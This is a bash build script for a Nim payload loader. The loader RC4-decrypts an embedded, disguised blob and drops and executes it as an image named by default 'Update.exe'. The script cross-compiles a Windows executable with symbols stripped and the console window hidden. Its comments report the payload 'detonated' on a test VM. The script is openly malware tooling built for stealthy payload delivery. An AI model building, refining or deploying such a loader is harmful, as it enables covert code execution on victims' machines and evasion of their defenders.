#!/usr/bin/env bash
# build.sh — build the native Nim loader.
#
#   ./build.sh test      run the Go<->Nim decode contract test (host Nim)
#   ./build.sh host      smoke-build the loader for the host (decode path only)
#   ./build.sh windows   cross-compile a Windows x64 PE via mingw (compile-verified)
#   ./build.sh all       test + host + windows
#
# Toolchain (BUILD-HOST only — the target needs neither):
#   - nim        (brew install nim)
#   - mingw-w64  (brew install mingw-w64)  for the windows target
#
# HONESTY: this build host (darwin/arm64) can't run a Windows PE and Wine is
# unavailable, so the PE is only compile-/symbol-verified HERE. The decode->exec
# pipeline HAS been detonated once on a Windows 11 ARM64 VM (x64 emulation): loader
# exit 0, payload marker written. Re-detonate on a real target when the payload or
# winexec.nim FFI changes.
#
# The RC4 key and (optional) embedded payload are compile-time defines:
#   -d:rc4key:<string>        loader key (must match pkg/loaderpack)
#   -d:embed:<path>           staticRead a disguised blob into the binary
#   -d:disguiseHint:<raw|txt|json>  disguise of the embedded blob
#   -d:procName:<name.exe>    dropped/executed image name (default Update.exe)
set -euo pipefail
cd "$(dirname "$0")"

CMD="${1:-all}"
NIMFLAGS="--hints:off --warnings:off -d:release --opt:size"

do_test() {
  echo "[*] Go<->Nim decode contract (tests/tdecrypt.nim)"
  nim c -r $NIMFLAGS tests/tdecrypt.nim
}

do_host() {
  echo "[*] Host smoke-build (decode path; execution is windows-only)"
  nim c $NIMFLAGS -o:rd_loader_host rd_loader.nim
  echo "    -> $(pwd)/rd_loader_host"
}

do_windows() {
  echo "[*] Windows x64 cross-compile (mingw; compile-verified here, detonated on Win11 ARM64/x64-emu)"
  # -d:strip and --passL:-s strip symbols; --app:gui hides the console window.
  local MINGW="${MINGW_GCC:-x86_64-w64-mingw32-gcc}"
  if ! command -v "$MINGW" >/dev/null 2>&1; then
    echo "    !! $MINGW not found (brew install mingw-w64). Skipping Windows target." >&2
    return 0
  fi
  # Nim's -d:mingw doesn't auto-pick the cross gcc on macOS; point it explicitly.
  # -mwindows selects the GUI subsystem (no console window) at link time. NOTE:
  # do NOT use Nim's --app:gui here — on a macOS build host it wrongly triggers
  # a .app bundle instead of the PE subsystem flag.
  rm -f rd_loader.exe
  nim c $NIMFLAGS \
    --cpu:amd64 --os:windows \
    --cc:gcc --gcc.exe:"$MINGW" --gcc.linkerexe:"$MINGW" \
    -d:strip --passL:-s --passL:-mwindows \
    -o:rd_loader.exe rd_loader.nim
  echo "    -> $(pwd)/rd_loader.exe"
  file rd_loader.exe || true
}

case "$CMD" in
  test)    do_test ;;
  host)    do_host ;;
  windows) do_windows ;;
  all)     do_test; do_host; do_windows ;;
  *) echo "usage: $0 {test|host|windows|all}" >&2; exit 2 ;;
esac
echo "[✓] done: $CMD"
